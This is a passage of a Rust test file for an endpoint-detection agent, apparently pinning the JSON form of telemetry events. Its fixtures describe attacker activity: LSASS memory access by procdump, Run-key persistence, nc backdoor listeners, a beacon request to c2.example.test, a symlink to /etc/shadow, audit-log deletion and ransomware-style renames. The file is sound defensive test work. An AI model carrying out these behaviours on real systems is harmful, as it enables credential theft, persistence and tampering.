        &Event::RemoteThread(RemoteThreadEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1-2-3-1001".into(),
                    integrity_level: Some(0x3000),
                },
                timestamp_ns: 1_756_900_030_000_000_000,
                comm: "injector.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            creator_image_path: Some(r"C:\Users\Public\injector.exe".into()),
            target_pid: 5150,
            target_image_path: Some(r"C:\Windows\explorer.exe".into()),
            thread_id: 9001,
            start_address: 0x7ffb_1c2d_3e40,
        }),
        "remote_thread",
    );
}

#[test]
fn process_access_golden() {
    // v67 (https://github.com/synthaea-lab/agent/issues/41): an open of LSASS that can reach its memory, from Kernel-Audit-API-Calls EID 5.
    assert_golden(
        &Event::ProcessAccess(ProcessAccessEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1-2-3-500".into(),
                    integrity_level: Some(0x3000),
                },
                timestamp_ns: 1_756_900_030_000_000_000,
                comm: "procdump64.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            caller_image_path: Some(r"C:\Users\Public\procdump64.exe".into()),
            target_pid: 812,
            target_image_path: Some(r"C:\Windows\System32\lsass.exe".into()),
            desired_access: 0x1410,
            status: 0,
        }),
        "process_access",
    );
}

#[test]
fn registry_set_golden() {
    assert_golden(
        &Event::RegistrySet(RegistrySetEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_756_900_020_000_000_000,
                comm: "chrome-update.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            key: RegistryKey::Resolved {
                path: r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run".into(),
            },
            value_name: "ChromeUpdate".into(),
            data_type: 1,
            data: Some(r"C:\Users\Public\chrome-update.exe".into()),
        }),
        "registry_set",
    );
}

#[test]
fn registry_set_unresolved_golden() {
    // Opened relative to the process's HKCU root, which it opened before the session.
    assert_golden(
        &Event::RegistrySet(RegistrySetEvent {
            meta: EventMeta {
                pid: 4243,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-21-1-2-3-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_021_000_000_000,
                comm: "explorer.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            key: RegistryKey::Unresolved {
                relative_name: r"Software\Microsoft\Windows\CurrentVersion\Run".into(),
            },
            value_name: "Updater".into(),
            data_type: 1,
            data: None,
        }),
        "registry_set_unresolved",
    );
}

#[test]
fn assembly_load_golden() {
    // In-memory .NET assembly — execute-assembly / fileless injection signal.
    // flags = 0x2 (dynamic): the only kind the sensor forwards; file-backed loads
    // are dropped at the provider to avoid high-volume noise.
    assert_golden(
        &Event::AssemblyLoad(AssemblyLoadEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_060_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            assembly_name: "MyPayload, Version=0.0.0.0, Culture=neutral, PublicKeyToken=null"
                .into(),
            flags: 2,
        }),
        "assembly_load",
    );
}

#[test]
fn smb_connect_golden() {
    // PsExec-style lateral movement: the SMB client connects to a remote admin share.
    assert_golden(
        &Event::SmbConnect(SmbConnectEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_070_000_000_000,
                comm: "psexec.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            server_name: r"\\WIN-TARGET".into(),
        }),
        "smb_connect",
    );
}

#[test]
fn udp_send_golden() {
    // dnscat.exe tunneling DNS queries over UDP — large size (120 B) + port 53.
    // Primary signal for DNS-over-UDP C2 and data exfiltration (T1071.004).
    assert_golden(
        &Event::UdpSend(UdpSendEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_080_000_000_000,
                comm: "dnscat.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            daddr: "8.8.8.8".parse::<IpAddr>().unwrap(),
            dport: 53,
            size: 120,
        }),
        "udp_send",
    );
}

#[test]
fn udp_recv_golden() {
    assert_golden(
        &Event::UdpRecv(UdpRecvEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_090_000_000_000,
                comm: "dnsd".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            peer_addr: "203.0.113.42".parse::<IpAddr>().unwrap(),
            peer_port: 53,
            size: 120,
        }),
        "udp_recv",
    );
}

#[test]
fn connect_v6_golden() {
    assert_golden(
        &Event::Connect(ConnectEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unknown,
                timestamp_ns: 1_756_900_003_000_000_000,
                comm: "beacon".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            daddr: "2001:db8::1337".parse::<IpAddr>().unwrap(),
            dport: 8443,
        }),
        "connect",
    );
}

#[test]
fn listen_port_golden() {
    // A sock_diag snapshot catching a listener that wasn't there on a prior poll —
    // the "listen-port drift" scenario issue #92 targets. root/uid 0 process,
    // wildcard bind, high port: the shape a planted backdoor listener takes.
    assert_golden(
        &Event::ListenPort(ListenPortEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_090_000_000_000,
                comm: "sshd-backdoor".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            local_addr: "0.0.0.0".parse::<IpAddr>().unwrap(),
            local_port: 31337,
            protocol: schema::IPPROTO_TCP,
        }),
        "listen_port",
    );
}

#[test]
fn listen_port_without_protocol_defaults_to_tcp() {
    // A record from before https://github.com/synthaea-lab/agent/issues/40 (spooled events, server storage, the ML
    // corpus, every fixture under v40-v48) has no `protocol` field at all —
    // every collector was TCP-only back then, so that is what it actually was.
    // A literal here, not a read of `fixtures/v48/listen_port.json`: that file
    // can be pruned or regenerated independently of this test, which exercises
    // the default, not the fixture layout.
    let raw = r#"{
        "type": "listen_port",
        "meta": {
            "pid": 4242,
            "ppid": 1,
            "user": { "os": "unix", "uid": 0, "gid": 0 },
            "timestamp_ns": 1756900090000000000,
            "comm": "sshd-backdoor"
        },
        "local_addr": "0.0.0.0",
        "local_port": 31337
    }"#;
    let event: Event =
        serde_json::from_str(raw).expect("pre-#676 listen_port must still deserialize");
    match event {
        Event::ListenPort(e) => assert_eq!(
            e.protocol,
            schema::IPPROTO_TCP,
            "missing protocol must default to IPPROTO_TCP"
        ),
        other => panic!("expected ListenPort, got {other:?}"),
    }
}

#[test]
fn network_flow_golden() {
    // A conntrack flow joined against a sock_diag snapshot and attributed to the
    // owning PID — bytes/packets both directions, the volume feature a bare
    // ConnectEvent can't carry (issue #92's beacon-detection scenario).
    assert_golden(
        &Event::NetworkFlow(NetworkFlowEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_090_000_000_000,
                comm: "sshd-backdoor".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            local_port: 51000,
            daddr: "203.0.113.9".parse::<IpAddr>().unwrap(),
            dport: 443,
            protocol: 6,
            bytes_sent: Some(1240),
            bytes_received: Some(8890),
            packets_sent: Some(9),
            packets_received: Some(11),
        }),
        "network_flow",
    );
}

#[test]
fn exec_enriched_golden() {
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 6001,
                ppid: 700,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_005_000_000_000,
                comm: "payload".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/tmp/payload".into(),
            cmdline: "/tmp/payload".into(),
            argv: vec!["/tmp/payload".into()],
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad".into()),
            signature: Some(schema::Signature::Unsigned),
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_enriched",
    );
}

/// #983: a renamed Windows binary still carries its real name in the PE version
/// resource. `cmd.exe` copied to `svchost.exe` evaluated against a Sigma rule on
/// `OriginalFileName` is the whole point of this field.
#[test]
fn exec_windows_pe_info_golden() {
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 7700,
                ppid: 512,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_007_000_000_000,
                comm: "svchost.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "C:\\Users\\Public\\svchost.exe".into(),
            cmdline: "C:\\Users\\Public\\svchost.exe /c whoami".into(),
            argv: Vec::new(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad".into()),
            signature: Some(schema::Signature::Unsigned),
            original_file_name: Some("Cmd.Exe".into()),
            company_name: Some("Microsoft Corporation".into()),
            file_description: Some("Windows Command Processor".into()),
            product_name: Some("Microsoft® Windows® Operating System".into()),
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
            image_file_id: None,
            image_realpath: None,
        }),
        "exec_pe_info",
    );
}

#[test]
fn exec_container_golden() {
    // Attribution-only for now (issue #80): `id` from the cgroup path, `image`/`name`
    // await the Docker/containerd socket lookup (follow-up PR).
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 8842,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_006_000_000_000,
                comm: "nginx".into(),
                container: Some(schema::ContainerContext {
                    id: "a1b2c3d4e5f6789012345678901234567890abcdef1234567890abcdef123456".into(),
                    image: None,
                    name: None,
                }),
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/usr/sbin/nginx".into(),
            cmdline: "nginx -g daemon off;".into(),
            argv: ["nginx", "-g", "daemon off;"].map(String::from).into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_container",
    );
}

#[test]
fn auth_logon_golden() {
    // Successful interactive logon — no source address (local console/service
    // logons don't have one; `None` must round-trip as an absent field, not a
    // null, per `skip_serializing_if`). `comm` is `lsass.exe`: 4624/4625/4648/
    // 4672 are all written by the "Microsoft-Windows-Security-Auditing"
    // provider, which runs inside the LSA subsystem process — not
    // `winlogon.exe`, which does not itself write these audit records (see
    // `sensor.rs`'s `LSASS_COMM` doc).
    assert_golden(
        &Event::Auth(AuthEvent {
            meta: EventMeta {
                pid: 604,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_756_900_006_000_000_000,
                comm: "lsass.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            outcome: AuthOutcome::Success,
            kind: AuthKind::Logon,
            target_user: "victim".into(),
            target_user_sid: Some("S-1-5-21-1004336348-1177238915-682003330-1001".into()),
            source_address: None,
            status_code: None,
        }),
        "auth_logon",
    );
}

#[test]
fn session_reconnect_golden() {
    // An RDP client attached to a disconnected session (LocalSessionManager
    // 25): the session number and the client's address are what the
    // hijack rule compares across the disconnect and the reconnect.
    assert_golden(
        &Event::Session(SessionEvent {
            meta: session_meta(),
            state: SessionState::Reconnect,
            session_id: Some(2),
            target_user: r"LAB\alice".into(),
            source_address: Some("198.51.100.40".parse::<IpAddr>().unwrap()),
            console: false,
        }),
        "session_reconnect",
    );
}

#[test]
fn session_connect_golden() {
    // RemoteConnectionManager 1149: before any session exists, so no
    // `session_id` (absent, not null).
    assert_golden(
        &Event::Session(SessionEvent {
            meta: session_meta(),
            state: SessionState::Connect,
            session_id: None,
            target_user: r"LAB\alice".into(),
            source_address: Some("198.51.100.40".parse::<IpAddr>().unwrap()),
            console: false,
        }),
        "session_connect",
    );
}

#[test]
fn session_console_logoff_golden() {
    // A logoff names no client: `console` false and no address, which is
    // not the same as the console (`Address` = `LOCAL` on a 21/24/25).
    assert_golden(
        &Event::Session(SessionEvent {
            meta: session_meta(),
            state: SessionState::Logoff,
            session_id: Some(1),
            target_user: r"LAB\alice".into(),
            source_address: None,
            console: false,
        }),
        "session_logoff",
    );
}

/// The reporting service, not an actor: Terminal Services' svchost pid.
fn session_meta() -> EventMeta {
    EventMeta {
        pid: 2312,
        ppid: 0,
        user: User::Unknown,
        timestamp_ns: 1_759_600_000_000_000_000,
        comm: String::new(),
        container: None,
        process_generation: None,
        parent_process_generation: None,
    }
}

#[test]
fn auth_logon_failure_golden() {
    // Failed network logon: source address present, target_user_sid is the Null
    // SID (S-1-0-0) — what Windows reports in 4625 when the account name itself
    // never resolved to a real SID (a nonexistent or badly-typed username).
    assert_golden(
        &Event::Auth(AuthEvent {
            meta: EventMeta {
                pid: 604,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_756_900_007_000_000_000,
                comm: "lsass.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            outcome: AuthOutcome::Failure,
            kind: AuthKind::LogonFailure,
            target_user: "admin".into(),
            target_user_sid: Some("S-1-0-0".into()),
            source_address: Some("198.51.100.23".parse::<IpAddr>().unwrap()),
            status_code: Some("0xC000006D/0xC000006A".into()),
        }),
        "auth_logon_failure",
    );
}

#[test]
fn tls_capture_golden() {
    // v14 (#90): uprobes TLS plaintext tap. `data` is raw bytes, not a string —
    // it serializes as a JSON number array, and the fixture pins that (captured
    // plaintext may be non-UTF-8, so a string encoding would be lossy).
    assert_golden(
        &Event::TlsCapture(TlsCaptureEvent {
            meta: EventMeta {
                pid: 5150,
                ppid: 5100,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_008_000_000_000,
                comm: "curl".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            direction: TlsDirection::Write,
            lib_type: TlsLibraryType::OpenSsl,
            data: b"GET /beacon HTTP/1.1\r\nHost: c2.example.test\r\n\r\n".to_vec(),
        }),
        "tls_capture",
    );
}

#[test]
fn readline_input_golden() {
    // v14 (#90): shell readline capture — a builtin (`export`) that never execs,
    // exactly the visibility gap the variant exists for.
    assert_golden(
        &Event::ReadlineInput(ReadlineInputEvent {
            meta: EventMeta {
                pid: 6001,
                ppid: 6000,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_009_000_000_000,
                comm: "bash".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            shell_type: ShellType::Bash,
            input: "export PATH=/tmp/.hidden:$PATH".into(),
        }),
        "readline_input",
    );
}

#[test]
fn file_write_golden() {
    // v15 (#262): burst-write signal, no path — see FileWriteEvent's doc.
    assert_golden(
        &Event::FileWrite(FileWriteEvent {
            meta: EventMeta {
                pid: 7001,
                ppid: 7000,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_010_000_000_000,
                comm: "encryptor".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            fd: 4,
            bytes_requested: 4096,
        }),
        "file_write",
    );
}

#[test]
fn file_delete_golden() {
    // v15 (#262): log-tampering shape — deleting an audit trail.
    assert_golden(
        &Event::FileDelete(FileDeleteEvent {
            meta: EventMeta {
                pid: 7002,
                ppid: 7000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_011_000_000_000,
                comm: "rm".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/var/log/auth.log".into(),
        }),
        "file_delete",
    );
}

#[test]
fn file_rename_golden() {
    // v15 (#262): the ransomware signal — new_path's suffix relative to old_path's.
    // v31 (#459 part 1): executable_path, the renaming process's own exe path.
    assert_golden(
        &Event::FileRename(FileRenameEvent {
            meta: EventMeta {
                pid: 7003,
                ppid: 7000,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_012_000_000_000,
                comm: "encryptor".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            old_path: "/home/user/invoice.pdf".into(),
            new_path: "/home/user/invoice.pdf.locked".into(),
            exchange: false,
            executable_path: Some("/tmp/encryptor".into()),
        }),
        "file_rename",
    );
}

#[test]
fn file_rename_exchange_golden() {
    // v76: `renameat2(2)` with `RENAME_EXCHANGE`, the payload swapped with a cron job. Both paths
    // are destinations, which `exchange` is how a rule knows.
    assert_golden(
        &Event::FileRename(FileRenameEvent {
            meta: EventMeta {
                pid: 7004,
                ppid: 7000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_013_000_000_000,
                comm: "mv".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            old_path: "/etc/cron.d/backup".into(),
            new_path: "/tmp/payload".into(),
            exchange: true,
            executable_path: Some("/usr/bin/mv".into()),
        }),
        "file_rename_exchange",
    );
}

#[test]
fn a_rename_that_is_not_an_exchange_does_not_serialize_the_flag() {
    // The plain rename of v75 and before must come out byte for byte the same: `file_rename.json`
    // has no `exchange` key, and this is the one test that says why.
    let serialized = serde_json::to_value(Event::FileRename(FileRenameEvent {
        meta: EventMeta {
            pid: 1,
            ppid: 0,
            user: User::Unix { uid: 0, gid: 0 },
            timestamp_ns: 0,
            comm: "mv".into(),
            container: None,
            process_generation: None,
            parent_process_generation: None,
        },
        old_path: "/a".into(),
        new_path: "/b".into(),
        exchange: false,
        executable_path: None,
    }))
    .unwrap();
    assert!(serialized.get("exchange").is_none(), "{serialized}");
}

#[test]
fn a_v75_rename_fixture_deserializes_as_not_an_exchange() {
    let old: Event = serde_json::from_str(include_str!("fixtures/v75/file_rename.json"))
        .expect("a v75 rename deserializes under the v76 type");
    let Event::FileRename(rename) = old else {
        panic!("wrong variant")
    };
    assert!(!rename.exchange);
}

#[test]
fn file_link_symlink_golden() {
    // v76: a symlink in /tmp to the shadow file: a read through it names `/tmp/.x`.
    assert_golden(
        &Event::FileLink(FileLinkEvent {
            meta: EventMeta {
                pid: 7005,
                ppid: 7000,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_014_000_000_000,
                comm: "ln".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            kind: LinkKind::Symlink,
            target: "/etc/shadow".into(),
            link_path: "/tmp/.x".into(),
            executable_path: Some("/usr/bin/ln".into()),
        }),
        "file_link_symlink",
    );
}

#[test]
fn file_link_hardlink_golden() {
    // v76: a hard link of a staged payload into cron's directory, no executable path resolved.
    assert_golden(
        &Event::FileLink(FileLinkEvent {
            meta: EventMeta {
                pid: 7006,
                ppid: 7000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_015_000_000_000,
                comm: "ln".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            kind: LinkKind::Hardlink,
            target: "/tmp/payload".into(),
            link_path: "/etc/cron.d/job".into(),
            executable_path: None,
        }),
        "file_link_hardlink",
    );
}

#[test]
fn file_set_time_golden() {
    assert_golden(
        &Event::FileSetTime(FileSetTimeEvent {
            meta: EventMeta {
                pid: 7004,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_760_000_000_000_000_000,
                comm: String::new(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: r"C:\Users\alice\invoice.docx".into(),
            creation_time: None,
            last_access_time: None,
            last_write_time: Some(132_537_600_000_000_000),
            change_time: None,
        }),
        "file_set_time",
    );
}

#[test]
fn raw_volume_open_golden() {
    assert_golden(
        &Event::RawVolumeOpen(RawVolumeOpenEvent {
            meta: EventMeta {
                pid: 7004,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_760_000_000_000_000_000,
                comm: String::new(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            volume: r"\Device\HarddiskVolume3".into(),
            desired_access: 0x8000_0002,
        }),
        "raw_volume_open",
    );
}

#[test]
fn socket_bind_golden() {
    // v16 (#263): discrete real-time bind(2) trace — distinct from ListenPort's
    // periodic-poll semantics, see SocketBindEvent's doc.
    assert_golden(
        &Event::SocketBind(SocketBindEvent {
            meta: EventMeta {
                pid: 8001,
                ppid: 8000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_013_000_000_000,
                comm: "nc".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            local_addr: "0.0.0.0".parse().unwrap(),
            local_port: 4444,
        }),
        "socket_bind",
    );
}

#[test]
fn file_chmod_golden() {
    // v17 (#262 Phase 2): chmod +s on a world-writable binary — T1222.002.
    assert_golden(
        &Event::FileChmod(FileChmodEvent {
            meta: EventMeta {
                pid: 9001,
                ppid: 9000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_014_000_000_000,
                comm: "chmod".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/tmp/backdoor".into(),
            mode: 0o4755,
        }),
        "file_chmod",
    );
}

#[test]
fn file_chown_golden() {
    // v17 (#262 Phase 2): ownership handed to root — privilege-escalation shape.
    assert_golden(
        &Event::FileChown(FileChownEvent {
            meta: EventMeta {
                pid: 9002,
                ppid: 9000,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_015_000_000_000,
                comm: "chown".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/tmp/backdoor".into(),
            uid: 0,
            gid: 0,
        }),
        "file_chown",
    );
}

#[test]
fn file_setxattr_golden() {
    // v20 (#262 Phase 3): security.capability grant on a binary outside the usual
    // package-managed paths — the extended-attribute equivalent of chmod +s.
    assert_golden(
        &Event::FileSetxattr(FileSetxattrEvent {
            meta: EventMeta {
                pid: 9003,
                ppid: 9000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_016_000_000_000,
                comm: "setcap".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/tmp/backdoor".into(),
            name: "security.capability".into(),
        }),
        "file_setxattr",
    );
}

#[test]
fn file_removexattr_golden() {
    // v20 (#262 Phase 3): stripping security.selinux off a binary — anti-forensics/
    // evasion, independent of anything setxattr ever wrote.
    assert_golden(
        &Event::FileRemovexattr(FileRemovexattrEvent {
            meta: EventMeta {
                pid: 9004,
                ppid: 9000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_017_000_000_000,
                comm: "evade".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/tmp/backdoor".into(),
            name: "security.selinux".into(),
        }),
        "file_removexattr",
    );
}

#[test]
fn socket_listen_golden() {
    // v18 (#263 Phase 2): listen(2) with a correlated bind() address — the common
    // case (backdoor bind-then-listen), addr_resolved: true on the wire side.
    assert_golden(
        &Event::SocketListen(SocketListenEvent {
            meta: EventMeta {
                pid: 8002,
                ppid: 8000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_016_000_000_000,
                comm: "nc".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            local_addr: Some("0.0.0.0".parse().unwrap()),
            local_port: Some(4444),
            backlog: 1,
        }),
        "socket_listen",
    );
}

#[test]
fn socket_listen_unresolved_golden() {
    // v18 (#263 Phase 2): listen() with no correlated bind() — probe attached
    // after bind(), or the kernel implicit-bound at listen() time.
    assert_golden(
        &Event::SocketListen(SocketListenEvent {
            meta: EventMeta {
                pid: 8003,
                ppid: 8000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_017_000_000_000,
                comm: "nc".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            local_addr: None,
            local_port: None,
            backlog: 128,
        }),
        "socket_listen_unresolved",
    );
}

#[test]
fn tcc_decision_golden() {
    // v20 (#95): a TCC grant as joined from tccd's AUTHREQ_CTX + AUTHREQ_RESULT
    // unified-log pair — screen capture granted to an unsigned payload.
    assert_golden(
        &Event::TccDecision(TccDecisionEvent {
            meta: EventMeta {
                pid: 427,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "tccd".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            service: "kTCCServiceScreenCapture".into(),
            allowed: true,
            auth_value: 2,
            auth_reason: Some(11),
            client: Some("/Users/mal/.hidden/payload".into()),
        }),
        "tcc_decision",
    );
}

#[test]
fn gatekeeper_verdict_golden() {
    // v20 (#95): a syspolicyd `GK evaluateScanResult` record. `result_code` is
    // deliberately raw/uninterpreted — see the type's doc.
    assert_golden(
        &Event::GatekeeperVerdict(GatekeeperVerdictEvent {
            meta: EventMeta {
                pid: 672,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "syspolicyd".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            target: "com.evil.dropper".into(),
            team_id: Some("ABCDE12345".into()),
            signing_id: Some("com.evil.dropper".into()),
            result_code: 2,
        }),
        "gatekeeper_verdict",
    );
}

#[test]
fn file_quarantine_golden() {
    // v21 (#96): the quarantine xattr landed on a download, with the origin
    // URLs read back from kMDItemWhereFroms — the network→file link.
    assert_golden(
        &Event::FileQuarantine(FileQuarantineEvent {
            meta: EventMeta {
                pid: 812,
                ppid: 1,
                user: User::Unix { uid: 501, gid: 20 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "Safari".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/Users/mal/Downloads/invoice.app.zip".into(),
            agent: Some("Safari".into()),
            origin_url: Some("https://example.test/invoice.app.zip".into()),
            referrer_url: Some("https://example.test/downloads".into()),
        }),
        "file_quarantine",
    );
}

#[test]
fn mount_golden() {
    // v21 (#96): a read-only disk-image mount — the classic DMG delivery step.
    assert_golden(
        &Event::Mount(MountEvent {
            meta: EventMeta {
                pid: 941,
                ppid: 1,
                user: User::Unix { uid: 501, gid: 20 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "diskimagesiod".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            mount_point: "/Volumes/Installer".into(),
            source: Some("/dev/disk4s1".into()),
            fs_type: Some("hfs".into()),
            readonly: true,
            mounted: true,
        }),
        "mount",
    );
}

#[test]
fn signal_golden() {
    // v21 (#96): SIGKILL aimed at an ES-client process — the tamper subset the
    // sensor forwards; meta is the sender.
    assert_golden(
        &Event::Signal(SignalEvent {
            meta: EventMeta {
                pid: 6001,
                ppid: 6000,
                user: User::Unix { uid: 501, gid: 20 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "bash".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            signal: 9,
            target_pid: 400,
            target_image_path: Some("/usr/local/bin/synthaea-agent".into()),
            target_unit: None,
            sender_is_watchdog: false,
            sender_unreliable: false,
            signals_lost: 0,
        }),
        "signal",
    );
    // v66 (#1103): a signal to a listed security tool names its systemd unit.
    assert_golden(
        &Event::Signal(SignalEvent {
            meta: EventMeta {
                pid: 7001,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "pkill".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            signal: 9,
            target_pid: 612,
            target_image_path: Some("/usr/sbin/auditd".into()),
            target_unit: Some("auditd".into()),
            sender_is_watchdog: false,
            sender_unreliable: false,
            signals_lost: 0,
        }),
        "signal_unit",
    );
    // v66 (#1103): the sender is marked unreliable (`si_code` of interrupt or completion context).
    assert_golden(
        &Event::Signal(SignalEvent {
            meta: EventMeta {
                pid: 7001,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "python3".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            signal: 9,
            target_pid: 612,
            target_image_path: Some("/usr/sbin/auditd".into()),
            target_unit: Some("auditd".into()),
            sender_is_watchdog: false,
            sender_unreliable: true,
            signals_lost: 0,
        }),
        "signal_unreliable",
    );
    // v69 (#322): the sender is the agent's own watchdog.
    assert_golden(
        &Event::Signal(SignalEvent {
            meta: EventMeta {
                pid: 5000,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "watchdog".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            signal: 9,
